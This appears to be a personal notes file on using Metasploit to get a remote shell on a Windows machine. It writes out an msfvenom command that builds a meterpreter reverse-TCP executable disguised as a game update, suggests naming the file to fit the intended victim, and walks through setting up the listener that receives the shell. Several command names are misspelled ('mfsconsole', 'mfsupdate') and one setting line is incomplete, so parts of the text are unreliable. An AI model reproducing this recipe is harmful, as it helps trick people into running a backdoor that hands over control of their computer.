### Link to Metasploit Download: https://github.com/rapid7/metasploit-framework/wiki/Downloads-by-Version 

### Metasploit commands: 

mfsupdate - This will up date it to the latest version

         If the above command doesn't work use "apt update" as root


mfsconsole - to open up metasploit

### Exploits
1. Creating reverse shell by victum downloading malicious .exe.

> msfvenom -p windows/meterpreter/reverse_tcp -a x86 –platform windows -f exe LHOST=192.168.195.72 LPORT=4444 -o /root/Desktop/GTAVUpdate.exe

"The command above instructs msfvenom to generate a 32-bit Windows executable file that implements a reverse TCP connection for the payload. The format must be specified as being type .exe, and the local host (LHOST) and local port (LPORT) have to be defined. In our case, the LHOST is the IP address of our attacking Kali Linux machine that we got in the last command, and the LPORT is the port to listen on for a connection from the target once it has been compromised." ( Check reference with corresponding exploit number )

In addition, it doesn't matter what you call the file. What you call it might have to do with the person you are trying to get the reverse shell on.

 > mfsconsole

Next we are setting up the payload handler using the command: 

> use multi/handler

This is a very generic handler that is used in metasploit

> set payload windows/meterpreter/reverse_tcp

The file path used here is the one you created in the first command

> set LHOST 192.168.195.72

This is just letting metasploit know the ip address of the machine it is running on.

> LPORT 4444 

This is just letting metasploit know the port number of the machine you want the exploit to run on. I had trouble using the port they suggested however when I changed it to 4000 it worked perfectly fine.

> show options

This command is used to see the payload options and to make sure that you have given it all the correct information.

> run

Pretty self explanatory, this will begin the exploit under your specifications








